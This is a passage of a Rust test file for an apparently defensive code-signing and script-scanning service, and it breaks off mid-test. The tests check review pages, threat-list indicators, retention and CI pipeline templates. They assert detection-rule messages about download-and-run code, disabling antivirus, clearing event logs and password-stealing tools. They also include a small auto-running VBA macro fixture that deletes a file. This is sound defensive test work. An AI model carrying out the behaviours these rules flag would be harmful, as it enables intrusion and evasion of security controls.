    assert!(same.contains("sent the same file again, and it\u{2019}s signed</h2>"));
    assert!(same.contains("Nothing in it is different, so nobody needs this one."));
    assert!(!same.contains("Read it too"));
}
#[test]
fn long_scripts_are_split_and_say_so() {
    let (_, html) = pages()
        .into_iter()
        .find(|(n, _)| *n == "script-long")
        .unwrap();
    assert!(html.contains("You\u{2019}re looking at lines 1\u{2013}5000 of 12346."));
    assert!(
        html.contains("4007 more characters on this line")
            && html.matches(">Lines 10001\u{2013}12346</a>").count() == 2
    );
    assert!(html.contains("id=\"L5000\"") && !html.contains("id=\"L5001\""));
    // A finding on a later page links to that page, and one on this page stays on it.
    assert_eq!(crate::intake::line_link(5001, 1), "?page=2#L5001");
    assert_eq!(crate::intake::line_link(5000, 1), "#L5000");
}
/// The SIEM has a page of its own, named after the product when there's only one.
#[test]
fn siem_page_says_what_is_wrong_and_how_to_look() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let one = page("siem");
    for text in [
        "<h1>Sentinel</h1>",
        "</svg>Sentinel</a>",
        "812 of 812",
        "Send a test entry",
        "summarize Entries = dcount(Seq)",
    ] {
        assert!(one.contains(text), "{text}");
    }
    let several = page("siem-several");
    for text in [
        "<h1>SIEM</h1>",
        "775 of 812, 37 waiting",
        "It refused Brigalow",
        "Nothing is lost",
        "Syslog doesn\u{2019}t confirm",
        ", 1 not getting entries",
    ] {
        assert!(several.contains(text), "{text}");
    }
    let none = page("siem-none");
    assert!(none.contains("Not connected yet") && !none.contains("Send a test entry"));
    assert!(!page("audit-log").contains("Not getting through"));
}
#[test]
fn emails_say_what_to_do_and_nothing_can_decide_from_one() {
    let html = message().render().unwrap();
    if let Ok(dir) = std::env::var("BRIGALOW_UI_DIR") {
        std::fs::write(format!("{dir}/mail-review.html"), &html).unwrap();
    }
    // Each dot in a name is on its own, so a mail program can't turn a name into a link.
    assert!(html.contains("Restart-PrintSpooler<span>.</span>ps1"));
    for text in [
        "Hello Alex Chen",
        "Asked for by",
        "Read and decide",
        "never asks for your password",
    ] {
        assert!(html.contains(text), "{text}");
    }
    // Mail systems open links and load pictures on their own. The logo is the only picture, and it's
    // inside the message.
    assert_eq!(html.matches("<img").count(), 1);
    assert_eq!(html.matches("src=").count(), 1);
    assert!(html.contains("src=\"cid:brigalow-logo\"") && html.contains("alt=\"Brigalow\""));
    for text in ["<script", "<form", "decision", "http://", "url("] {
        assert!(!html.contains(text), "{text}");
    }
}
/// "Nothing found" is only said about what was really compared.
#[test]
fn every_script_says_whether_anything_known_to_be_bad_was_found() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let clean = page("script-signed");
    for text in [
        "No known indicators of compromise found",
        "Its fingerprints aren\u{2019}t on a threat list",
        "It didn\u{2019}t try to connect to anything",
        "Example CERT, 48,213 entries, updated <time",
    ] {
        assert!(clean.contains(text), "{text}");
    }
    let bad = page("script-blocked");
    for text in [
        "Indicators of compromise found",
        "On a threat list: updates.example.com",
        "<code>https://updates.example.com/steps.ps1</code>, line 2",
        "T1105 Ingress Tool Transfer",
        "https://attack.mitre.org/techniques/T1059/001/",
    ] {
        assert!(bad.contains(text), "{text}");
    }
    assert!(!page("script-checking").contains("indicators-heading"));

    let (listed, _) = sample(Sample::Signed);
    let mut intake = listed.intake;
    // Without a list, it doesn't claim the addresses are clean.
    let compared = intake.compared.as_mut().unwrap();
    compared.lists[0].updated = None;
    compared.mentions = 3;
    let some = indicators(&intake, &Reading::default()).unwrap();
    assert_eq!((some.label, some.tone), ("Partly checked", ""));
    assert_eq!(
        some.addresses,
        "3 found, but not compared with a threat list"
    );
    assert!(some.lists.is_empty() && some.file.contains("Not compared"));
    // A malware match counts on its own, and says why the sandbox has nothing to say.
    let report = intake.report.as_mut().unwrap();
    report.antivirus.infected = Some("Win.Test.EICAR".into());
    report.detonation.completed = false;
    let bad = indicators(&intake, &Reading::default()).unwrap();
    assert_eq!(
        (bad.label, bad.malware.as_str()),
        ("Found", "Matched Win.Test.EICAR")
    );
    assert!(bad.sandbox.contains("already blocked"));
    // What it tried to reach is shown even when nothing is listed.
    let report = intake.report.as_mut().unwrap();
    report.antivirus.infected = None;
    report.detonation.events = vec![SandboxEvent {
        kind: EventKind::Network,
        detail: "203.0.113.9 port 443".into(),
    }];
    let tried = indicators(&intake, &Reading::default()).unwrap();
    assert_eq!(tried.sandbox, "Tried to reach 203.0.113.9 port 443");
    // Scripts from before this existed say so.
    intake.compared = None;
    assert!(indicators(&intake, &Reading::default())
        .unwrap()
        .addresses
        .contains("Not looked for"));
}
#[test]
fn threat_lists_and_email_pages_say_what_is_wrong() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let lists = page("threats");
    for text in [
        "Signed files now on a threat list",
        "Get-LargeFiles.ps1",
        "It didn\u{2019}t accept Brigalow",
        "48,213",
        ", 2 need attention",
        "It explains the finding",
        "706",
        "can\u{2019}t update",
    ] {
        assert!(lists.contains(text), "{text}");
    }
    let quiet = page("threats-quiet");
    assert!(quiet.contains("48,213") && !quiet.contains("now on a threat list"));
    assert!(!quiet.contains("can\u{2019}t update"));
    assert!(page("threats-none").contains("No lists yet"));
    let listed = page("script-listed");
    assert!(listed.contains("This signed script is now on a threat list"));
    assert!(!listed.contains("Download signed script") && !listed.contains("Use this copy"));
    let failing = page("email-failing");
    for text in ["Not getting through", "send from this mailbox", "Lee Park"] {
        assert!(failing.contains(text), "{text}");
    }
    assert!(page("email").contains(">Working<"));
    // Without email, nobody hears that an administrator has been locked out. So the page says where to look instead.
    let none = page("email-none");
    for text in [
        "Not set up yet",
        "nobody is told",
        "an administrator being blocked",
        "/audit?show=access",
    ] {
        assert!(none.contains(text), "{text}");
    }
    assert!(!page("email").contains("nobody is told"));
    for name in ["email", "email-none"] {
        assert!(page(name).contains("a role that comes from a group is never in an email"));
    }
}
#[test]
fn retention_pages_say_when_files_go_and_how_to_stop_it() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let starting = page("retention-starting");
    for text in [
        "Deleting starts <time",
        "At least 214 files (1.3 GB) will be deleted for good then",
        "empty both boxes and save",
        "Kept for 365 days",
        "nothing is deleted for 24 hours",
    ] {
        assert!(starting.contains(text), "{text}");
    }
    let running = page("retention");
    assert!(running.contains("Kept for 365 days") && running.contains("Kept for 90 days"));
    assert!(page("retention-none").contains("Kept for good"));
    let auditor = page("retention-auditor");
    assert!(
        auditor.contains("Only an administrator can change how long files are kept")
            && !auditor.contains("<input data-slot")
    );
    let error = page("retention-error");
    assert!(error.matches("aria-invalid").count() == 1 && error.contains("from 7 to 36,500."));
    assert!(error.contains("Nothing was saved") && error.contains("value=\"3 months\""));
    let kept = page("script-kept");
    assert!(
        kept.contains("Download it before")
            && kept.contains("keeps working after the certificate expires")
    );
    let bare = page("script-no-timestamp");
    assert!(
        bare.contains("<dt>Stops working</dt>")
            && bare.contains("Upload the original again before then")
    );
    let mut late = script(Sample::Signed, "sam");
    late.outcome.works_until(Some(NOW - 60), NOW);
    let late = late.render().unwrap();
    assert!(late.contains("<dt>Stopped working</dt>") && !late.contains("before then"));
    let deleted = page("script-deleted");
    assert!(
        deleted.contains("has since deleted its copy")
            && deleted.contains("Record of the deleted file")
    );
    assert!(!deleted.contains("Download signed") && !deleted.contains("Download the original"));
}
/// A reviewer of a file from a build has only these facts to go on.
#[test]
fn a_build_request_says_where_it_came_from_in_plain_words() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let html = page("request");
    let (checked, unchecked) = html.split_once("What the sender says").unwrap();
    let places: Vec<_> = [
        "<dt>Repository</dt><dd><code>example-org/tools<",
        "<dt>Branch or tag</dt><dd><code>refs/heads/main<",
        "<dt>Environment</dt><dd><code>production<",
        "<dt>Commit</dt>",
        "<dt>Run number</dt>",
        "<dt>Identity</dt>",
    ]
    .iter()
    .map(|fact| checked.find(fact).unwrap_or_else(|| panic!("{fact}")))
    .collect();
    assert!(places.is_sorted(), "{places:?}");
    // What nobody checked never sits with what Brigalow did.
    assert!(!checked.contains("2.4.1</code>") && unchecked.contains("2.4.1</code>"));
    assert!(unchecked.contains("Nobody has checked these"));
}
/// Tidying a page must never take these away. People need them before they choose something they can't undo.
#[test]
fn safety_messages_stay() {
    for (name, text) in [
        (
            "scripts",
            "Take out passwords and private information first",
        ),
        (
            "scripts-with-everything",
            "Take out passwords and private information first",
        ),
        (
            "folders",
            "Take out passwords and private information first",
        ),
        ("folder", "Take out passwords and private information first"),
        ("folder", "don\u{2019}t assume they\u{2019}re safe"),
        ("scripts", "100 MB at once"),
        (
            "scripts-no-key",
            "Wait until that’s fixed before you upload",
        ),
        (
            "folders-no-key",
            "Wait until that’s fixed before you upload",
        ),
        ("folder-no-key", "Wait until that’s fixed before you upload"),
        (
            "folder-key-off",
            "Ask your IT security team before you use copies people already have",
        ),
        ("retention", "Old files are deleted for good"),
        ("retention-none", "Old files are deleted for good"),
        ("retention-starting", "will be deleted for good then"),
        ("policies", "You can\u{2019}t change or delete a policy"),
        (
            "policies",
            "signatures stop working when the certificate ends",
        ),
        (
            "policies",
            "Nobody can approve their own request, and one rejection stops it",
        ),
        ("policies", "Risky uploaded files are never signed this way"),
        (
            "key-detail",
            "You can\u{2019}t change the certificate after that",
        ),
        ("key-detail", "You can\u{2019}t turn it back on"),
        ("user", "stops them signing in again"),
        (
            "script-build-github",
            "make one that isn\u{2019}t in the commit",
        ),
        (
            "script-build-unknown",
            "Brigalow doesn\u{2019}t know which one",
        ),
        ("script-can-stop", "Copies already on computers still run"),
        ("script-can-stop", "You can\u{2019}t undo this"),
        ("script-still-needed", "Stopping it can\u{2019}t be undone"),
        (
            "script-still-needed",
            "copies already on computers still run",
        ),
        ("retention-review", "Nothing is stopped by itself"),
        ("numbers", "an overdue file can still be used"),
        (
            "script-news-reader",
            "Copies already on computers still run",
        ),
        (
            "script-news-stopped",
            "copies already on computers still run",
        ),
        ("script-listed", "copies already on computers still run"),
        ("script-signed", "Use this copy, not the original"),
        (
            "script-key-off",
            "Ask your IT security team before you use it",
        ),
        ("script-review-key-off", "because it can’t be signed"),
        (
            "downloads",
            "The one on the file\u{2019}s own page is for the original",
        ),
        (
            "downloads",
            "The fingerprint changes as soon as someone saves the file",
        ),
        ("downloads", "They may have shared it since"),
        ("macro-signed", "Use this copy, not the original"),
        ("macro-review", "You still need to read the code."),
        (
            "macro-words-nothing",
            "That doesn\u{2019}t mean the code does nothing",
        ),
        ("installer-signed", "Use this copy, not the original"),
        ("threats", "copies already on computers still run"),
        ("request", "Checks before signing"),
    ] {
        let page = pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
        assert!(page.contains(text), "{name}: {text}");
    }
    // "Nothing found" is never left to look like a promise, even before the details are opened.
    for name in [
        "script-review",
        "script-signed",
        "macro-review",
        "program-review",
    ] {
        let page = pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
        let (_, after) = page
            .split_once("No known indicators of compromise found")
            .unwrap();
        let shown = after.split("</summary>").next().unwrap();
        assert!(
            shown.contains("It doesn\u{2019}t prove that it\u{2019}s safe"),
            "{name}"
        );
    }
}
#[test]
fn a_hold_is_shown_only_to_people_who_look_into_things() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    // The uploader's own page never mentions it.
    assert!(!page("script-signed").to_lowercase().contains("on hold"));
    let can = page("script-can-hold");
    assert!(can.contains(">Put on hold<") && !can.contains("End the hold"));
    // Nobody has to wonder, before they choose it, whether the uploader finds out.
    assert!(can.contains("the person who uploaded it isn\u{2019}t told"));
    let held = page("script-on-hold");
    for text in [
        "This file is on hold",
        "Case SEC-2041",
        "Held by",
        ">End the hold<",
        "Why are you ending the hold?",
    ] {
        assert!(held.contains(text), "{text}");
    }
    let ending = page("script-hold-ending");
    assert!(ending.contains("hold ends <time") && ending.contains(">Put on hold<"));
    let list = page("retention");
    assert!(list.contains("Files on hold") && list.contains("Ends <time"));
    assert!(!page("retention-none").contains("Files on hold"));
}
/// Guides are only useful while they match the screen.
/// What people copy into Azure DevOps and GitHub, which nobody can test for them first.
#[test]
fn the_ready_made_pipelines_have_everything_they_need() {
    let text = build("azure-devops").pipeline;
    let github = build("github").pipeline;
    let sender = include_str!("../../../scripts/windows/Send-ForSigning.ps1");
    for option in [
        "Pipeline",
        "Folder",
        "SignedFolder",
        "Server",
        "Organisation",
        "Project",
    ] {
        assert!(text.contains(&format!("-{option}")), "{option}");
        assert!(github.contains(&format!("-{option}")), "{option}");
        assert!(sender.contains(&format!("] ${option}")), "{option}");
    }
    for part in [
        "https://brigalow.example.gov.au\n",
        &Uuid::from_u128(1).to_string(),
        &Uuid::from_u128(2).to_string(),
        "SYSTEM_ACCESSTOKEN: $(System.AccessToken)",
        "artifact: signed",
        "  - cron: '*/30 * * * *'\n",
    ] {
        assert!(text.contains(part), "{part}");
    }
    // With this, Azure DevOps would never stop trying, even after a build has passed.
    assert!(!text.contains("always"));
    assert!(!text.contains('\t') && text.is_ascii());
    for part in [
        "-Server https://brigalow.example.gov.au\n",
        &format!("-Project {}\n", Uuid::from_u128(2)),
        "id-token: write",
        "contents: read",
        "persist-credentials: false",
        // Without this, signed scripts from folders such as .github would go missing.
        "include-hidden-files: true",
        "path: ${{ runner.temp }}/signed\n",
    ] {
        assert!(github.contains(part), "{part}");
    }
    let actions: Vec<_> = github.lines().filter(|l| l.contains("uses: ")).collect();
    assert_eq!(actions.len(), 2);
    for action in actions {
        let commit = action.split_once('@').unwrap().1;
        assert!(commit.len() == 40 && commit.bytes().all(|b| b.is_ascii_hexdigit()));
    }
    assert!(!github.contains('\t') && github.is_ascii());
    let one = [(Uuid::nil(), "Finance".into())];
    assert!(help::Build::new("github", "https://b.example", Uuid::nil(), &[]).is_none());
    assert!(help::Build::new("other", "https://b.example", Uuid::nil(), &one).is_none());
}
/// What Visual Studio Code is told to run, and how it reads the answer.
#[test]
fn the_editors_task_sends_the_open_file_as_the_person_using_it() {
    let task = |e: &help::Editor| serde_json::from_str::<serde_json::Value>(&e.tasks).unwrap();
    let one = task(&editor());
    let first = &one["tasks"][0];
    assert_eq!(one["version"], "2.0.0");
    let args: Vec<&str> = first["args"]
        .as_array()
        .unwrap()
        .iter()
        .map(|a| a.as_str().unwrap())
        .collect();
    let after = |name: &str| args[args.iter().position(|a| *a == name).unwrap() + 1];
    assert_eq!(after("-ExecutionPolicy"), "AllSigned");
    assert_eq!(after("-OneFile"), "${file}");
    assert_eq!(after("-File"), "${userHome}\\Brigalow\\Send-ForSigning.ps1");
    assert_eq!(after("-Server"), "https://brigalow.example.gov.au");
    assert_eq!(after("-Organisation"), Uuid::from_u128(1).to_string());
    assert_eq!(after("-Project"), Uuid::from_u128(2).to_string());
    assert_eq!(
        after("-Application"),
        "33333333-3333-3333-3333-333333333333"
    );
    assert_eq!(after("-Tenant"), "44444444-4444-4444-4444-444444444444");
    // Every option it uses is one the script has.
    let sender = include_str!("../../../scripts/windows/Send-ForSigning.ps1");
    for option in &args[args.iter().position(|a| *a == "-OneFile").unwrap()..] {
        if let Some(name) = option.strip_prefix('-') {
            assert!(sender.contains(&format!("] ${name}")), "{name}");
        }
    }
    // With several projects, each has a name of its own, and only one of them answers to the keyboard.
    let two = help::Editor::new(
        "https://b.example",
        Uuid::nil(),
        &[
            (Uuid::nil(), "A".into()),
            (Uuid::nil(), "B \"quoted\"".into()),
        ],
        "app",
        "https://idp.example",
    );
    let all = task(&two);
    let is = |n: usize| {
        (
            all["tasks"][n]["label"].as_str().unwrap().to_string(),
            all["tasks"][n]["group"]["isDefault"].as_bool().unwrap(),
        )
    };
    assert_eq!(is(0), ("Get this script signed (A)".into(), true));
    assert_eq!(
        is(1),
        ("Get this script signed (B \"quoted\")".into(), false)
    );
    assert!(
        !two.tasks.contains("-Tenant")
            && two.sign_in == "az login --allow-no-subscriptions --scope api://app/cli"
    );
    // Nobody is offered it where nobody can sign in that way.
    let off = Shell {
        editor: false,
        ..developer("help")
    };
    assert!(!help::index(off, &person("sam"))
        .render()
        .unwrap()
        .contains("Visual Studio Code"));
    assert!(help::index(developer("help"), &person("sam"))
        .render()
        .unwrap()
        .contains("/help/vs-code"));
}
#[test]
fn guides_name_only_buttons_links_and_messages_that_exist() {
    let screens: String = pages().into_iter().map(|(_, html)| html).collect();
    let rules = include_str!("../../../deploy/sandbox/analyse.ps1").replace('\'', "\u{2019}");
    let guides = guides();
    let mut named = 0;
    for (slug, html) in &guides {
        for label in html.split("<b class=\"ui\">").skip(1) {
            let label = label.split("</b>").next().unwrap();
            assert!(screens.contains(&format!(">{label}")), "{slug}: {label}");
            named += 1;
        }
        for link in html
            .split("href=\"/orgs/00000000-0000-0000-0000-000000000001")
            .skip(1)
        {
            let path = link.split(['"', '?', '#']).next().unwrap();
            let known = match path.strip_prefix("/help/") {
                Some(topic) => help::TOPICS.iter().any(|t| t.slug == topic),
                None => [
                    "",
                    "/scripts",
                    "/folders",
                    "/signed",
                    "/signed/numbers",
                    "/requests",
                    "/keys",
                    "/policies",
                    "/users",
                    "/audit",
                    "/siem",
                    "/threats",
                    "/email",
                    "/retention",
                    "/help",
                    "/logout",
                    "/tools/Send-ForSigning.ps1",
                ]
                .contains(&path),
            };
            assert!(known, "{slug}: {path}");
        }
    }
    assert!(named > 30, "{named}");
    let guide = |slug: &str| &guides.iter().find(|(s, _)| *s == slug).unwrap().1;
    // Every status and effect someone can see is explained.
    let statuses = guide("statuses");
    let seen = EVERY.iter().map(|kind| script(*kind, "alex").status.label);
    for label in seen.chain(["Signing", "Note", "Caution", "Stops signing"]) {
        assert!(statuses.contains(&format!(">{label}</span>")), "{label}");
    }
    // The fixes use the scanner's own words.
    let fixes = guide("not-signed");
    for message in [
        "PowerShell can\u{2019}t read this line",
        "Downloads code and runs it",
        "Decodes hidden text and runs it",
        "Starts PowerShell with a hidden, encoded command",
        "which is often misused to load malware",
        "Changes Microsoft Defender settings",
        "Refers to password-stealing tools",
        "Tries to switch off antivirus script scanning",
        "Clears or removes event logs",
        "Loads a program straight from memory",
    ] {
        assert!(
            rules.contains(message) && fixes.contains(message),
            "{message}"
        );
    }
    assert!(fixes.contains("This file matches known malware"));
    // So do the ones for macros.
    let rules = include_str!("../../brigalow-core/src/macros.rs").replace("\\u{2019}", "\u{2019}");
    let fixes = guide("macros");
    for message in [
        "Starts PowerShell with a hidden command",
        "Downloads something, saves it and starts a program",
        "which is often misused to load malware",
        "Changes Office\u{2019}s own macro security settings",
        "Uses Windows functions for putting code into memory",
        "Refers to password-stealing tools",
    ] {
        assert!(
            rules.contains(message) && fixes.contains(message),
            "{message}"
        );
    }
    assert!(fixes.contains("This file matches known malware, or is on a threat list"));
    assert!(fixes.contains("Mentions an address which is on a threat list"));
    let rules = include_str!("../../brigalow-core/src/programs.rs");
    let fixes = guide("programs");
    for message in [
        "Starts PowerShell with a hidden command",
        "Downloads code and runs it",
        "which is often misused to load malware",
        "Changes Microsoft Defender settings",
        "Makes Windows start a different program in place of another",
        "Refers to password-stealing tools",
    ] {
        assert!(
            rules.contains(message) && fixes.contains(message),
            "{message}"
        );
    }
}
/// Code that hides some of what it does, and some that the rules know nothing about.
const HIDES: &str = "Private Sub Workbook_Open()\r\n    Dim tool As Object, which As String\r\n    which = Range(\"B2\").Value\r\n    Set tool = CreateObject(which)\r\n    tool.Run Range(\"B3\").Value\r\n    Application.DisplayAlerts = False\r\n    Kill ThisWorkbook.Path & \"\\old.csv\"\r\n    MsgBox \"Help is at https://intranet.example.gov.au\"\r\nEnd Sub\r\n";
const PLAIN: &str =
    "Sub Total()\r\n    Range(\"A1\").Value = Range(\"A2\").Value + 1\r\nEnd Sub\r\n";
fn macro_words(code: &str) -> PageTemplate {
    let file = office::sample::Sample::new("xlsm", code).build();
    macros_in(Sample::Waiting, "alex", &file)
}
/// The part of the page that says what the code can do.
fn words_on(page: &str) -> &str {
    let (_, after) = page.split_once("id=\"words\"").unwrap();
    after.split("</section>").next().unwrap()
}
/// AT-MAC-06
#[test]
fn a_reviewer_reads_what_macros_can_do_before_the_code() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let review = page("macro-review");
    let words = words_on(&review);
    for text in [
        "Run by itself when the file opens, going by the name Workbook_Open: <a",
        "Use Outlook, which can send email: <a",
        "Use another Office program, or another copy of this one (Outlook): <a",
        "Create, save or copy files: <a",
        ">Reports, line 7</a>, <a",
        "Not recognised, but still possible",
        "so look for them yourself as you read the code.",
        "Starting programs, ",
        "You still need to read the code.",
        "What this can\u{2019}t see",
    ] {
        assert!(words.contains(text), "{text}: {words}");
    }
    assert!(!words.contains("may be incomplete"));
    // It comes before the findings and the code, and each link goes to a line on the page.
    let place = |text: &str| review.find(text).unwrap();
    assert!(place("id=\"words\"") < place("id=\"found-heading\""));
    assert!(place("id=\"words\"") < place("id=\"source-heading\""));
    let links: Vec<_> = words.split("href=\"#").skip(1).collect();
    assert!(links.len() > 4);
    for link in links {
        let id = link.split('"').next().unwrap();
        assert!(review.contains(&format!("<li id=\"{id}\"")), "{id}");
    }

    let hidden = page("macro-words-hidden");
    let words = words_on(&hidden);
    let place = |text: &str| {
        words
            .find(text)
            .unwrap_or_else(|| panic!("{text}: {words}"))
    };
    assert!(place("This list may be incomplete,") < place("<dt>It can</dt>"));
    for text in [
        "works out which one as it runs: <a",
        ">ThisWorkbook, line 4</a>",
        "Delete files or folders: <a",
        "Turn Office\u{2019}s own warnings on or off",
        "Runs something, and the rules can\u{2019}t tell what",
        "Mentions connecting to the internet or another computer, perhaps only in text",
        "There\u{2019}s no list for this file, because the code hides some of what it does.",
    ] {
        place(text);
    }

    // Finding nothing isn't good news, and the page doesn't make it sound like that.
    let nothing = page("macro-words-nothing");
    assert!(words_on(&nothing).contains("That doesn\u{2019}t mean the code does nothing."));
    assert!(!words_on(&page("macro-review")).contains("recognise anything"));
    // No list of what wasn't recognised when nobody can say, and the same title, so that people see why.
    assert!(!hidden.contains("so look for them yourself"));
    let strange =
        macro_words("Sub A()\r\n    Set o = CreateObject(\"MMC20.Application\")\r\nEnd Sub\r\n");
    let strange = strange.render().unwrap();
    let words = words_on(&strange);
    assert!(words.contains("uses something that the rules don\u{2019}t know. It could do anything"));
    assert!(
        words.contains("Not recognised, but still possible") && !words.contains("tarting programs")
    );
    // Nothing is said before the checks are done.
    assert!(!page("macro-checking").contains("id=\"words\""));
    // Scripts and programs have none of this, and neither does a file whose code has gone.
    for other in ["script-review", "program-review", "installer-signed"] {
        assert!(!page(other).contains("id=\"words\""), "{other}");
    }
}
/// AT-MAC-06: nobody can read it as leave to skip the code.
#[test]
fn what_macros_can_do_is_never_a_verdict() {
    for name in [
        "macro-review",
        "macro-own",
        "macro-words-hidden",
        "macro-words-nothing",
    ] {
        let page = pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
        let words = words_on(&page);
        let said = words.to_lowercase();
        for judging in [
            "safe",
            "harmless",
            "risk",
            "trust",
            "clean",
            "no problems",
            "score",
            "looks fine",
            "data-tone",
            "class=\"badge",
            "<svg",
            "\u{2713}",
            "\u{2714}",
        ] {
            assert!(!said.contains(judging), "{name}: {judging}");
        }
        for always in [
            "You still need to read the code.",
            "never run it",
            "What this can\u{2019}t see",
        ] {
            assert!(words.contains(always), "{name}: {always}");
        }
        // It's never folded away, so the limits are read with the list.
        assert!(!words.contains("<details") && !words.contains("<summary"));
    }
}
#[test]
fn macros_are_shown_for_what_they_are() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let review = page("macro-review");
    for text in [
        "These macros need your decision",
        "Macros in this file",
        "No code in Sheet1.",
        "OLE Automation",
        // Numbered as they are in Office's editor.
        ">ThisWorkbook, line 1</a>",
        "Can run by itself, without anyone choosing it: Workbook_Open",
        "Uses Outlook, so it may send email",
        "1 compared. None are on a threat list",
        "<code>example.gov.au</code>, Reports, line 17",
        "Brigalow can\u{2019}t run macros",
        "Approve these macros",
        "Download the code",
        "Text in ChooseMonth",
        "/help/macros#review",
    ] {
        assert!(review.contains(text), "{text}");
    }
    assert!(!review.contains("Every macro needs a reviewer"));
    // Every link to a module lands on its heading, and its numbers start again there.
    let modules = review.split("id=\"macros-heading\"").nth(1).unwrap();
    let modules = modules.split("</table>").next().unwrap();
    let mut links = 0;
    for link in modules.split("href=\"#L").skip(1) {
        let line = link.split('"').next().unwrap();
        let name = link.split('>').nth(1).unwrap().split('<').next().unwrap();
        let heading = format!("<h3 class=\"source-name\" id=\"L{line}\">{name}");
        let section = review.split(&heading).nth(1).unwrap();
        assert!(section.contains("start=\"1\""), "{name}");
        links += 1;
    }
    assert_eq!(links, 3);
    for name in [
        "macro-checking",
        "macro-review",
        "macro-own",
        "macro-signed",
        "macro-blocked",
        "macro-rejected",
    ] {
        let html = page(name);
        let text = html.split("<main").nth(1).unwrap().to_lowercase();
        for wrong in [
            "this script",
            "signed script",
            "the script",
            "whole script",
            "sandbox run",
            "approve this",
        ] {
            assert!(!text.contains(wrong), "{name}: {wrong}");
        }
    }
    let blocked = page("macro-blocked");
    assert!(blocked.contains("Starts PowerShell with a hidden command"));
    // Nothing about macros where they're turned off.
    assert!(!page("scripts").contains(".xlsm") && page("scripts-with-macros").contains(".xlsm"));
    let off = Shell {
        takes: Takes::default(),
        ..developer("help")
    };
    let index = help::index(off, &person("sam")).render().unwrap();
    assert!(!index.contains("Office macros") && !index.contains("programs and installers"));
}
#[test]
fn a_signed_file_says_what_was_found_since() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let fine = "I\u{2019}ve read it, and it\u{2019}s fine";
    let reader = page("script-news-reader");
    for text in [
        "This signed script needs a reviewer",
        fine,
        "Stop it",
        "at the time",
        "href=\"#L3\"",
    ] {
        assert!(reader.contains(text), "{text}");
    }
    // The question comes after the script, not before it.
    assert!(reader.find(fine) > reader.find("source-heading"));
    // Whoever uploaded it can still download it, but can't be the one who says it's fine.
    let author = page("script-news-author");
    assert!(author.contains("Download signed script") && !author.contains(fine));
    assert!(author.contains("Nothing, unless a reviewer contacts you"));
    let read = page("script-news-read");
    assert!(read.contains("read this after it was signed") && !read.contains(fine));
    let own = page("script-news-own");
    assert!(
        own.contains("You read this after it was signed")
            && own.contains("You said it\u{2019}s fine")
    );
    // Whoever thinks better of it can still stop it.
    assert!(
        own.contains("Found something wrong?") && own.contains("Stop it") && !own.contains(fine)
    );
    let stopped = page("script-news-stopped");
    assert!(
        stopped.contains("This signed script has been stopped")
            && stopped.contains("reads the payroll share")
    );
    // Nothing on the page may say it's fine when it isn't.
    for name in [
        "script-news-harmful",
        "script-news-stopped",
        "script-listed",
    ] {
        let blocked = page(name);
        assert!(
            blocked.contains("Nobody can download it from Brigalow"),
            "{name}"
        );
        assert!(blocked.contains("Downloads stopped"), "{name}");
        for wrong in [
            fine,
            "Download signed script",
            "Download the original",
            "The signed copy",
            "Use this copy",
            "No known indicators of compromise found",
            ">None found<",
            ">Nothing risky found<",
            ">What the checks found<",
        ] {
            assert!(!blocked.contains(wrong), "{name}: {wrong}");
        }
    }
}
#[test]
fn no_page_promises_a_quick_signature_when_a_person_reads_everything() {
    let nothing = Takes {
        without_review: WithoutReview::Nothing,
        ..EVERYTHING
    };
    let reads_all = |at| Shell {
        takes: nothing,
        ..developer(at)
    };
    for topic in help::TOPICS.iter() {
        let Some(page) = help::topic(
            reads_all("help"),
            &person("sam"),
            topic.slug,
            ENTRA,
            (None, None),
        ) else {
            continue;
        };
        let text = page.render().unwrap();
        for wrong in [
            "is signed straight away",
            "are signed straight away",
            "signed automatically don",
            "It passed every check, or",
        ] {
            assert!(!text.contains(wrong), "{}: {wrong}", topic.slug);
        }
    }
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let waiting = page("script-review-by-choice");
    assert!(waiting.contains("Your organisation has a person read every script. The checks found nothing risky in this one."));
    assert!(waiting.contains("Nothing risky found"));
    // Nobody is told that where the checks did find something.
    assert!(!page("script-review").contains("a person read every script"));
}
/// A script that's waiting for a reviewer, with a password in it.
fn with_password(who: &str) -> PageTemplate {
    let (mut listed, content) = sample(Sample::Waiting);
    let detail = "Looks like it has a password or key written in it. Everyone who can open the script can read that";
    let reasons = &mut listed.intake.verdict.as_mut().unwrap().reasons;
    reasons.push(finding(Severity::Medium, "stored-password", detail, 5));
    let content = format!(
        "{}\n$adminPassword = 'not a real one'\n",
        content.trim_end()
    );
    shown(&listed, &content, who)
}
/// Whoever uploaded it was told they needn't do anything, while a password they'd have to change sat in the file.
#[test]
fn a_password_in_a_script_is_dealt_with_before_the_review() {
    let page = |name: &str| pages().into_iter().find(|(n, _)| *n == name).unwrap().1;
    let author = page("script-password-author");
    assert!(author.contains("Change that password or key now"));
    assert!(!author.contains("need to do anything"));
    assert!(!author.contains("Before you decide"));
    let reviewer = page("script-review-password");
    assert!(reviewer.contains("Before you decide") && reviewer.contains("reject this and ask"));
    assert!(!reviewer.contains("Change that password or key now"));
    // Nobody hears about a password when there isn't one.
    for other in ["script-review", "script-review-by-choice"] {
        assert!(!page(other).contains("password or key"), "{other}");
    }
}
/// Someone whose script is blocked shouldn't have to go looking for how to fix it.
#[test]
fn every_block_on_a_script_says_how_to_fix_it() {
    let rules = concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../deploy/sandbox/analyse.ps1"
    );
    let rules = std::fs::read_to_string(rules).unwrap();
    let mut names = std::collections::BTreeSet::new();
    for (at, _) in rules.match_indices("'high'") {
        let before = rules[..at].trim_end_matches([' ', ',', '\'']);
        let name = before.rsplit('\'').next().unwrap();
        if !name.is_empty() && name.bytes().all(|b| b.is_ascii_lowercase() || b == b'-') {
